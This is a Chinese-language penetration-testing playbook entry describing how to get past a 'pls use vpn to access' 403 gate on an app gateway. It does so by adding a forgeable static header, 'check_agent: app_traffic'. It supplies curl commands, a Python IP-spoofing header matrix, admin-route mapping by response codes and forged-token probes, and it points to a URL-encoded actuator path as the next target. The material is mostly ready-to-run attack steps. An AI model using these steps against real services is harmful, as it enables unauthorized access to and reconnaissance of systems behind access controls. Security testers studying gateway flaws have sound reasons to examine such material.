# 「pls use vpn to access」VPN 门绕过 —— check_agent 静态头（可伪造）

## 0. 判据速览

| 判断 | 结论 | 证据 |
|---|---|---|
| 403 页是不是 IP / VPN 白名单门 | **不是**。是单个请求头 `check_agent: app_traffic` 的开关 | 无该头 403/21B；加该头 → 200（同 URL、同出口、同 UA） |
| 伪造来源 IP 头能否开门 | **不能**。6 种头 × 5 个 IP × 2 路径 = 30 组单头全 403/21B | matrix1.jsonl |
| 开门后 admin 面 | 存在但被 accessLink 层拦：HTTP 200 + `{"code":499}`；与 404 可区分 | /v1/admin/... 、/v1/spot/fund/internal/... |
| 对本实例 token 做过差分吗 | 做了：无 token / 垃圾 token / 自签 HS256 → 499 完全同码，**无鉴权绕过面** | sign_probe |

结论一句话：**门只是一个可伪造的静态头，不是网络层访问控制。** 越门后可做只读测绘与公开接口读取；真正的 admin 鉴权仍由门后 accessLink/ValidToken 层负责，本条目不宣称后者被绕过。

## 1. 前置条件

- 目标 host 公网可达（本条目为 Cloudflare 边缘，回源后才进自研网关；403 页 `Server: cloudflare`）。
- 无需账号、token、Cookie、白名单出口 IP，无需改代理/换 IP。
- HTTPS 自签或需要忽略校验时用 `-k`；本机环境代理若污染直连，`curl.exe --noproxy '*'` / requests `trust_env=False`。

## 2. 基线：门长什么样

```bash
curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' https://<TARGET>/
# 403 21

curl -sk https://<TARGET>/v1/admin/user/list
# HTTP/1.1 403
# Content-Length: 21
# pls use vpn to access
```

要点：**21 字节固定串**是这个门的指纹。看到它就不要再花预算猜 IP 白名单或扫内网出口。

## 3. 开门（唯一阳性对照）

```bash
curl -sk -D - https://<TARGET>/v1/app/public/app-info/versions \
     -H 'check_agent: app_traffic'
```

期望：

```http
HTTP/1.1 200 OK
X-Upstream-Addr: 10.9.137.86:8080
X-Upstream-Service: default-gateway-app-80
X-Upstream-Status: 200

{"code":0,"msg":"Success.","data":[{"client":"android-google-play","version":"111",...},
 {"client":"ios-enterprise","version":"1.3.5","build":7059,...}]}
```

判据必须做成**同 URL、同出口、同 UA，只增删一个头**的 A/B：
- 403 + 21B + `pls use vpn to access` → 门在；
- 200 + 业务 JSON + 出现 `X-Upstream-Service` / `X-Upstream-Addr` → 已穿过门到达应用网关上游。

可选：试 `check_agent` 的其他取值（app_web / h5 / admin 等），本目标只验证了 `app_traffic` 为真值。

## 4. 阴性对照：证明不是 IP 白名单（照抄即可否证）

```python
import requests
requests.packages.urllib3.disable_warnings()
T = "https://<TARGET>"
paths = ["/", "/v1/admin/user/list"]
ips = ["127.0.0.1", "10.18.128.68", "10.18.129.209", "183.162.232.75", "10.18.139.201"]
headers_map = {
    "X-Forwarded-For":   lambda ip: ip,
    "X-Real-IP":         lambda ip: ip,
    "CF-Connecting-IP":  lambda ip: ip,
    "True-Client-IP":    lambda ip: ip,
    "X-Client-IP":       lambda ip: ip,
    "Forwarded":         lambda ip: f"for={ip}",
}
s = requests.Session(); s.trust_env = False; s.verify = False
for p in paths:
    for h, fmt in headers_map.items():
        for ip in ips:
            r = s.get(T + p, headers={h: fmt(ip)}, timeout=15)
            print(p, h, ip, r.status_code, len(r.content), r.text[:40].replace("\n", " "))
```

本目标实测结果：**30 组全部 403 / 21B**，没有一组变成 200/401/业务码 → 门不读任何转发类来源头。

链式/双头同样无效：`X-Forwarded-For: "a, 127.0.0.1, b"`、XFF+X-Real-IP、XFF+CF-Connecting-IP、True-Client-IP+X-Client-IP、Forwarded+XFF。`X-Originating-IP / X-Remote-IP / X-Remote-Addr / Client-IP` 亦无效。
`Host: admin.<domain>` 只命中 Cloudflare 的 HTML 403（≈253B，`<title>403 Forbidden</title>`），`X-Forwarded-Host` 不参与路由（仍按原 vhost 走 default-gateway-app-80）。

## 5. 越门后的判读（区分 404 / 499 / 401）

```bash
# 管理/内部路由：存在但被 accessLink 层拦 → HTTP 200 + {"code":499}
curl -sk https://<TARGET>/v1/admin/spot-admin/visa/wallets/balance -H 'check_agent: app_traffic'
curl -sk https://<TARGET>/v1/spot/fund/internal/fund-cmd        -H 'check_agent: app_traffic'
# -> {"code":499,"msg":"Illegal request.","msgInfo":{"template":"Illegal request."}}

# 用户面：未登录/无效 token → 401
curl -sk https://<TARGET>/v1/user/getUserInfo -H 'check_agent: app_traffic'
# -> {"code":401,"msg":"Token expire."}
```

映射关系（重要，别把 499 当漏洞）：
- **404**：路由不存在。
- **499 Illegal request.**：路由存在，但被门后 accessLink / ValidToken 前置层判定非法 → 只能作为**管理面存在性暴露**的佐证。
- **401 Token expire.**：用户面 token 校验层。
- **200 + 业务 JSON**：真正可达。

token 差分实验（证明无鉴权绕过）：同一路由分别用①不带 token ②垃圾 token `aaa.bbb.ccc` ③自签 HS256（`{"iss":"ex","sysUserId":...}`）④prod 的 RS256 token，回显全部 `{"code":499}` 或无差别 401 → 该层的判定不依赖 token 内容，本环境凭据体系与生产不同，不能横向复用生产 token。

## 6. 常见失败原因 / 陷阱

1. **只打 IP 伪造矩阵**：浪费几十发仍全 403，误判为"门打不开"。先试 `check_agent: app_traffic`。
2. **把 403 页的 Server: cloudflare 当成本地 WAF**：门的判定在 CF 回源后的应用网关内，换边缘节点/换出口 IP 都不会改变结果。
3. **走环境代理导致偶发 502/超时**：少量 ProxyError/ReadTimeout 不是判据，重试后再定性；必要时 `--noproxy '*'`。
4. **把 499 当成"管理后台已拿下"**：499 只是存在性信号，未过 accessLink；写操作一律不要在这个层面尝试。
5. **拿生产 token 打测试环境**：上游 pod 网段不同（test 10.9.x vs prod 10.18.x），token secret 也不同，回 `Token expire`，不代表门后不可达。
6. **`check_agent` 放错位置**：必须作为请求头，不要拼进 query/body；大小写不敏感但推荐原样 `app_traffic`。

## 7. 侦察价值清单（越门后可做）

- 公开接口：版本/内测包 build、公告、配置等（`/v1/app/public/*`）——无需凭据。
- 路由存在性测绘：对候选用例批量打，按 404 / 499 / 401 / 200 四态归类，绘制管理面与内部服务面。
- 若后续拿到**本测试环境自己的**有效用户 token，再回到 `%61ctuator/env`、admin 面继续；本条目不含该部分验证。